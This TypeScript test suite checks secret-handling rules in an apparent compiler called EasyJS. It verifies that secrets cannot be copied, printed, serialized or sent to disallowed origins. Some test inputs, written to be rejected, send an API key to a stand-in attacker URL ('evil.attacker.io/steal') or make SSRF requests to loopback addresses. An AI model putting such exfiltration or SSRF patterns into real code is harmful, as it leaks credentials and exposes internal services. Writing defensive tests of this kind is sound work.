import {
  compileEasyJS,
  createWorkerRealmBridge,
  PPR_ISOLATION_GUARANTEES,
  runEasyJS,
  runEasyJSAsync,
  runEasyJSInterpreted,
  parse,
  tokenize,
  type AuthorizedRequestPayload,
} from '../src/compiler/index.ts';
import { ASTInterpreter } from '../src/compiler/interpreter/interpreter.ts';
import type { TestCaseResult } from './lexer.test.ts';

function assertTrue(cond: boolean, message: string): void {
  if (!cond) throw new Error(message);
}

function assertCompileBlocked(source: string, label: string, expectedCode?: string): void {
  const res = compileEasyJS(source);
  assertTrue(
    !res.success && !res.securityVerdict.approved,
    `Expected compile rejection for [${label}] but compilation succeeded`
  );
  if (expectedCode) {
    assertTrue(
      res.diagnostics.some(
        (d) =>
          d.severity === 'error' &&
          (Boolean(d.title?.includes(expectedCode)) || d.message.includes(expectedCode))
      ),
      `Expected ${expectedCode} diagnostic for [${label}], got: ${res.diagnostics
        .map((d) => `${d.title}: ${d.message}`)
        .join(' | ')}`
    );
  }
}

export async function runPrivateRealmsTests(): Promise<TestCaseResult[]> {
  const tests: Array<{ name: string; fn: () => Promise<void> | void }> = [
    {
      name: 'Parses secret variables, private realms with capabilities/origins, secret class, and named args',
      fn: () => {
        const src = `
secret API_KEY = "sk-live-999"

private realm DatabaseRealm allow [encrypt, network("https://api.example.com")] {
  secret DB_PASSWORD = "db-password-secret"
  let cipher = crypto.encrypt(DB_PASSWORD, "hello")
}

secret class SecureConfig {
  secret TOKEN = "protected-token-123"
  public label = "cfg"

  public requestData(url) {
    return server.request(
      url: url,
      authorization: TOKEN
    )
  }
}

let cfg = new SecureConfig()
print(cfg.label)
`;
        const lex = tokenize(src);
        const parsed = parse(lex.tokens);
        const parseErrors = parsed.diagnostics.filter((d) => d.severity === 'error');
        assertTrue(parseErrors.length === 0, `Unexpected parse errors: ${parseErrors.map((e) => e.message).join('; ')}`);

        const secretDecl = parsed.ast.body.find((s) => s.kind === 'VarDeclaration' && s.isSecret);
        assertTrue(Boolean(secretDecl), 'Expected top-level secret VarDeclaration');

        const realmDecl = parsed.ast.body.find((s) => s.kind === 'PrivateRealmDeclaration');
        assertTrue(Boolean(realmDecl && realmDecl.kind === 'PrivateRealmDeclaration'), 'Expected PrivateRealmDeclaration AST node');
        if (realmDecl && realmDecl.kind === 'PrivateRealmDeclaration') {
          assertTrue(realmDecl.name === 'DatabaseRealm', 'Expected realm name DatabaseRealm');
          assertTrue(
            Boolean(realmDecl.capabilities?.includes('encrypt') && realmDecl.capabilities?.includes('network')),
            'Expected realm capabilities parsed'
          );
          assertTrue(
            Boolean(realmDecl.allowedOrigins?.includes('https://api.example.com')),
            'Expected realm allowed origin parsed'
          );
        }

        const clsDecl = parsed.ast.body.find((s) => s.kind === 'ClassDeclaration' && s.isSecretClass);
        assertTrue(Boolean(clsDecl && clsDecl.kind === 'ClassDeclaration'), 'Expected secret class AST node');
        if (clsDecl && clsDecl.kind === 'ClassDeclaration') {
          assertTrue(clsDecl.fields.some((f) => f.isSecret && f.name === 'TOKEN'), 'Expected secret field TOKEN');
          assertTrue(clsDecl.methods.some((m) => m.name === 'requestData'), 'Expected method requestData without fn keyword');
        }
      },
    },

    {
      name: 'Preserves contextual identifiers (secret, realm, allow) as ordinary variable names',
      fn: () => {
        const src = `
let secret = "not-a-keyword-in-let"
let realm = "public"
let allow = true
print(secret, realm, allow)
`;
        const sync = runEasyJS(src);
        assertTrue(sync.success, `Expected ordinary identifiers to compile: ${sync.diagnostics.map((d) => d.message).join('; ')}`);
        assertTrue(
          sync.execution?.logs.join(' ').includes('not-a-keyword-in-let public true') ?? false,
          'Expected contextual keywords to retain ordinary variable semantics'
        );
      },
    },

    {
      name: 'Compile-time blocks secret immutability violations (PPR001)',
      fn: () => {
        assertCompileBlocked('secret K = "abc-1234"\nK = "xyz"', 'reassignment', 'PPR001');
        assertCompileBlocked('secret K = "abc-1234"\nK += "xyz"', 'compound assign', 'PPR001');
        assertCompileBlocked('secret N = "1234"\nN++', 'increment', 'PPR001');
        assertCompileBlocked('secret K = "abc-1234"\ndelete K', 'delete secret', 'PPR001');
      },
    },

    {
      name: 'Compile-time blocks copying, aliasing, containers, pointers, generics, lambdas, and reflection (PPR002/PPR003)',
      fn: () => {
        assertCompileBlocked('secret K = "my-secret"\nlet copy = K', 'copy into let', 'PPR002');
        assertCompileBlocked('secret K = "my-secret"\nlet arr = [K]', 'store in array', 'PPR002');
        assertCompileBlocked('secret K = "my-secret"\nlet m = { key: K }', 'store in map', 'PPR002');
        assertCompileBlocked('secret K = "my-secret"\nlet p = &K', 'borrow pointer to secret', 'PPR002');
        assertCompileBlocked('secret K = "my-secret"\nlet o = own K', 'own pointer to secret', 'PPR002');
        assertCompileBlocked('struct Box { val }\nsecret K = "my-secret"\nlet b = Box { val: K }', 'struct field secret', 'PPR002');
        assertCompileBlocked('secret K = "my-secret"\nlet fnWrap = () => K', 'lambda returning secret', 'PPR00');
        assertCompileBlocked('fn leak<T>(x: T) { return x }\nsecret K = "my-secret"\nlet y = leak(K)', 'generic function bypass');
        assertCompileBlocked('secret K = "my-secret"\nlet r = Reflect.ownKeys(K)', 'reflection on secret');
      },
    },

    {
      name: 'Compile-time blocks all leak channels (print, f-string, ops, conditions, return, throw, json, db) (PPR004)',
      fn: () => {
        assertCompileBlocked('secret K = "secret-val"\nprint(K)', 'print secret', 'PPR004');
        assertCompileBlocked('secret K = "secret-val"\nlet s = f"val={K}"', 'fstring interpolation', 'PPR004');
        assertCompileBlocked('secret K = "secret-val"\nlet s = "prefix-" + K', 'string concat', 'PPR004');
        assertCompileBlocked('secret K = "secret-val"\nlet b = K == "secret-val"', 'comparison', 'PPR004');
        assertCompileBlocked('secret K = "secret-val"\nif (K) { print("exists") }', 'boolean condition', 'PPR004');
        assertCompileBlocked('secret K = "secret-val"\nlet t = !K', 'boolean negation', 'PPR004');
        assertCompileBlocked('fn f() {\n  secret K = "secret-val"\n  return K\n}', 'return secret', 'PPR004');
        assertCompileBlocked('secret K = "secret-val"\nthrow K', 'throw secret', 'PPR004');
        assertCompileBlocked('import json from "stdlib/json"\nsecret K = "secret-val"\nprint(json.stringify(K))', 'json.stringify secret', 'PPR004');
        assertCompileBlocked('secret K = "secret-val"\ndb.save("leaks", { k: K })', 'db.save secret');
      },
    },

    {
      name: 'Compile-time blocks external secret class field access, inheritance, and spoofing trusted APIs',
      fn: () => {
        assertCompileBlocked(
          'secret class C { secret TOKEN = "top-secret" }\nlet c = new C()\nprint(c.TOKEN)',
          'external secret field read'
        );
        assertCompileBlocked(
          'secret class Base { secret S = "top-secret" }\nclass Child extends Base {}',
          'extending secret class'
        );
        assertCompileBlocked(
          'secret class C { secret TOKEN = "top-secret"\npublic tag = "ok" }\nlet c = new C()\nprint(keys(c))',
          'inspecting secret class keys',
          'PPR009'
        );
        assertCompileBlocked(
          'import json from "stdlib/json"\nsecret class C { secret TOKEN = "top-secret" }\nlet c = new C()\nprint(json.stringify(c))',
          'serializing secret class',
          'PPR009'
        );
        assertCompileBlocked(
          'secret K = "secret-val"\nlet server = { request: (x) => x }\nserver.request(url: "https://api.example.com", authorization: K)',
          'shadowing server namespace',
          'PPR003'
        );
        assertCompileBlocked(
          'secret K = "secret-val"\nlet crypto = { hmac: (k, d) => d }\nprint(crypto.hmac(K, "hi"))',
          'shadowing crypto namespace',
          'PPR003'
        );
      },
    },

    {
      name: 'Enforces private realm isolation, capability permissions, and origin allowlists at compile time',
      fn: () => {
        // Cross-realm leak (secret from AuthRealm used outside or in OtherRealm)
        assertCompileBlocked(
          `
private realm VaultA allow [auth] {
  secret TOKEN_A = "realm-a-secret"
}
let res = auth.createToken(TOKEN_A, { sub: "u1" })
`,
          'out-of-realm secret use'
        );

        // Missing capability (encrypt-only realm calling auth.createToken)
        assertCompileBlocked(
          `
private realm EncryptOnly allow [encrypt] {
  secret KEY = "enc-key-1234"
  let tok = auth.createToken(KEY, { sub: "u1" })
}
`,
          'missing auth capability',
          'PPR010'
        );

        // Origin allowlist violation
        assertCompileBlocked(
          `
private realm ApiOnly allow [network("https://api.trusted.com")] {
  secret API_KEY = "trusted-api-key"
  let r = server.request(url: "https://evil.attacker.io/steal", authorization: API_KEY)
}
`,
          'disallowed target origin',
          'PPR010'
        );

        // SSRF blocked even with authorization handle
        assertCompileBlocked(
          `
secret API_KEY = "trusted-api-key"
let r = server.request(url: "http://127.0.0.1:8080/internal", authorization: API_KEY)
`,
          'SSRF loopback URL in server.request'
        );
      },
    },

    {
      name: 'Executes crypto & auth capability operations identically across Sync, Async, and ASTInterpreter without leaking secrets',
      fn: async () => {
        const src = `
private realm CryptoAuthRealm allow [auth, sign, encrypt] {
  secret SIGNING_KEY = "super-secret-hmac-key-9876"
  secret ENC_KEY = "super-secret-aes-key-4321"

  let mac = crypto.hmac(SIGNING_KEY, "order:42")
  let sig = crypto.signWithSecret(SIGNING_KEY, "payload-data")
  let okSig = crypto.verifyWithSecret(SIGNING_KEY, "payload-data", sig)
  let badSig = crypto.verifyWithSecret(SIGNING_KEY, "tampered-data", sig)

  let box = crypto.encrypt(ENC_KEY, "classified-message")
  let plain = crypto.decrypt(ENC_KEY, box)

  let jwt = auth.createToken(SIGNING_KEY, { role: "admin", uid: 7 })
  let claims = auth.verifyToken(SIGNING_KEY, jwt)

  print(okSig, badSig, plain, claims.role, mac.length > 10)
}
`;
        const syncRes = runEasyJS(src);
        assertTrue(syncRes.success, `Sync compile failed: ${syncRes.diagnostics.map((d) => d.message).join('; ')}`);
        assertTrue(!syncRes.execution?.error, `Sync runtime error: ${syncRes.execution?.error}`);
        const syncLogs = syncRes.execution?.logs.join('\n') ?? '';
        assertTrue(syncLogs.includes('true false classified-message admin true'), `Unexpected sync output: ${syncLogs}`);
        assertTrue(!syncLogs.includes('super-secret-hmac-key-9876') && !syncLogs.includes('super-secret-aes-key-4321'), 'Raw secret leaked into sync logs');

        const asyncRes = await runEasyJSAsync(src);
        assertTrue(asyncRes.success && !asyncRes.execution?.error, `Async run failed: ${asyncRes.execution?.error}`);
        const asyncLogs = asyncRes.execution?.logs.join('\n') ?? '';
        assertTrue(asyncLogs.includes('true false classified-message admin true'), `Unexpected async output: ${asyncLogs}`);
        assertTrue(!asyncLogs.includes('super-secret-hmac-key-9876'), 'Raw secret leaked into async logs');

        const interpRes = await runEasyJSInterpreted(src);
        assertTrue(interpRes.success && !interpRes.execution?.error, `Interpreter run failed: ${interpRes.execution?.error}`);
        const interpLogs = interpRes.execution?.logs.join('\n') ?? '';
        assertTrue(interpLogs.includes('true false classified-message admin true'), `Unexpected interpreter output: ${interpLogs}`);
        assertTrue(!interpLogs.includes('super-secret-hmac-key-9876'), 'Raw secret leaked into interpreter logs');

        const finalVarsText = JSON.stringify(interpRes.execution?.finalVariables ?? []);
        assertTrue(!finalVarsText.includes('super-secret-hmac-key-9876'), 'Raw secret leaked into finalVariables snapshot');
      },
    },

    {
      name: 'Secret class SecureConfig injects host Authorization header in server.request across Sync, Async, and Interpreter while hiding secret fields',
      fn: async () => {
        const src = `
secret class SecureConfig {
  secret TOKEN = "protected-bearer-token-xyz"
  public name = "prod-client"

  public requestData(url) {
    return server.request(
      url: url,
      authorization: TOKEN
    )
  }

  public signPayload(msg) {
    return crypto.signWithSecret(TOKEN, msg)
  }
}

let cfg = new SecureConfig()
let sig = cfg.signPayload("hello")
let res = cfg.requestData("https://api.example.com/v1/profile")
print(cfg.name, res.status, res.data.user, sig.length > 5)
`;
        const verifyRunner = async (
          label: string,
          runner: (s: string, o: { onAuthorizedRequest: (p: AuthorizedRequestPayload) => unknown }) => Promise<{ success: boolean; diagnostics: Array<{ message: string }>; execution?: { error?: string; logs: string[] } }> | { success: boolean; diagnostics: Array<{ message: string }>; execution?: { error?: string; logs: string[] } }
        ) => {
          const captured: AuthorizedRequestPayload[] = [];
          const runOut = await runner(src, {
            onAuthorizedRequest: (req) => {
              captured.push(req);
              return { status: 200, data: { user: 'alice' } };
            },
          });
          assertTrue(runOut.success, `${label} compile failed: ${runOut.diagnostics.map((d) => d.message).join('; ')}`);
          assertTrue(!runOut.execution?.error, `${label} execution error: ${runOut.execution?.error}`);
          assertTrue(captured.length === 1, `${label} expected 1 outbound authorized request, got ${captured.length}`);
          assertTrue(
            captured[0].headers['Authorization'] === 'Bearer protected-bearer-token-xyz',
            `${label} expected host-injected Bearer header, got ${JSON.stringify(captured[0].headers)}`
          );
          assertTrue(captured[0].url === 'https://api.example.com/v1/profile', `${label} unexpected target URL`);
          const logs = runOut.execution?.logs.join('\n') ?? '';
          assertTrue(logs.includes('prod-client 200 alice true'), `${label} unexpected logs: ${logs}`);
          assertTrue(!logs.includes('protected-bearer-token-xyz'), `${label} raw secret leaked to logs!`);
        };

        await verifyRunner('runEasyJSAsync', runEasyJSAsync);
        await verifyRunner('runEasyJSInterpreted', runEasyJSInterpreted);

        const syncOnlySrc = `
secret class SecureConfig {
  secret TOKEN = "protected-bearer-token-xyz"
  public name = "prod-client"
  public signPayload(msg) {
    return crypto.signWithSecret(TOKEN, msg)
  }
}
let cfg = new SecureConfig()
let sig = cfg.signPayload("hello")
print(cfg.name, sig.length > 5)
`;
        const syncRes = runEasyJS(syncOnlySrc);
        assertTrue(syncRes.success && !syncRes.execution?.error, `Sync secret class failed: ${syncRes.execution?.error}`);
        assertTrue(
          syncRes.execution?.logs.join('\n').includes('prod-client true') ?? false,
          `Unexpected sync secret class output: ${syncRes.execution?.logs.join('\n')}`
        );
      },
    },

    {
      name: 'ASTInterpreter enforces runtime protections against secret leakage, mutation, destroyed realms, and error scrubbing',
      fn: async () => {
        // Test runtime secret error scrubbing in interpreter directly
        const errScrubSrc = `
secret KEY = "ultra-sensitive-token-9999"
try {
  throw "Something failed with ultra-sensitive-token-9999 inside"
} catch e {
  print(e)
}
`;
        const interpErr = await runEasyJSInterpreted(errScrubSrc);
        assertTrue(interpErr.success && !interpErr.execution?.error, `Error scrubbing test failed to run: ${interpErr.execution?.error}`);
        const errLog = interpErr.execution?.logs.join('\n') ?? '';
        assertTrue(!errLog.includes('ultra-sensitive-token-9999'), 'Tracked secret leaked inside catch variable');
        assertTrue(errLog.includes('<secret [protected]>'), 'Expected scrubbed placeholder in catch log');

        // Verify raw interpreter runtime also blocks invalid external property reads even if static check bypassed
        const lex = tokenize(`
secret class Vault {
  secret API_KEY = "hidden-vault-value"
  public tag = "v1"
}
let v = new Vault()
print(v.API_KEY)
`);
        const parsed = parse(lex.tokens);
        const directRes = await new ASTInterpreter().execute(parsed.ast);
        assertTrue(Boolean(directRes.error), 'Expected ASTInterpreter to block external access to secret class field at runtime');
        assertTrue(!String(directRes.error).includes('hidden-vault-value'), 'Runtime error leaked secret value');

        // Verify SSRF block even when server.request is called on loopback IP via dynamic URL in interpreter
        const ssrfSrc = `
secret API_KEY = "token-ssrf-test"
let u = "http://127.0.0.1/secret"
let res = server.request(url: u, authorization: API_KEY)
print(res.status)
`;
        const ssrfRes = await runEasyJSInterpreted(ssrfSrc);
        assertTrue(Boolean(ssrfRes.execution?.error), 'Expected runtime SSRF rejection on loopback server.request');
        assertTrue(!String(ssrfRes.execution?.error).includes('token-ssrf-test'), 'SSRF error must not expose secret value');
      },
    },

    {
      name: 'Exposes honest browser isolation guarantees and safe Worker bridge fallback metadata',
      fn: async () => {
        assertTrue(PPR_ISOLATION_GUARANTEES.immutableSecrets === true, 'Expected immutableSecrets metadata');
        assertTrue(
          PPR_ISOLATION_GUARANTEES.browserLimitationNotice.toLowerCase().includes('browser owner'),
          'Expected honest disclosure about browser owner/host visibility'
        );

        const bridge = createWorkerRealmBridge('BrowserSecretRealm', ['network']);
        assertTrue(bridge.realmName === 'BrowserSecretRealm', 'Expected realm name on Worker bridge');
        assertTrue(
          bridge.securityNote === PPR_ISOLATION_GUARANTEES.browserLimitationNotice,
          'Expected securityNote matching PPR_ISOLATION_GUARANTEES'
        );
        if (!bridge.workerIsolated) {
          let rejected = false;
          try {
            await bridge.invokeAuthorized('network.fetch', {});
          } catch {
            rejected = true;
          }
          assertTrue(rejected, 'Unavailable Worker bridge must fail closed instead of pretending isolation');
        }
        bridge.destroy();
      },
    },
  ];

  const results: TestCaseResult[] = [];
  for (const t of tests) {
    try {
      await t.fn();
      results.push({ suite: 'PowerScript Private Realms (PPR)', name: t.name, passed: true });
    } catch (err) {
      results.push({
        suite: 'PowerScript Private Realms (PPR)',
        name: t.name,
        passed: false,
        error: err instanceof Error ? err.message : String(err),
      });
    }
  }
  return results;
}

if (
  typeof process !== 'undefined' &&
  process.argv[1] &&
  (process.argv[1].endsWith('private-realms.test.ts') ||
    process.argv[1].endsWith('private-realms.test.js'))
) {
  runPrivateRealmsTests()
    .then((res) => {
      const failed = res.filter((r) => !r.passed);
      for (const f of failed) {
        console.error(`FAIL: [${f.suite}] ${f.name} -> ${f.error}`);
      }
      console.log(`PPR Tests: ${res.length - failed.length} passed, ${failed.length} failed`);
      if (failed.length > 0) process.exit(1);
      process.exit(0);
    })
    .catch((err) => {
      console.error('Fatal PPR test error:', err);
      process.exit(1);
    });
}
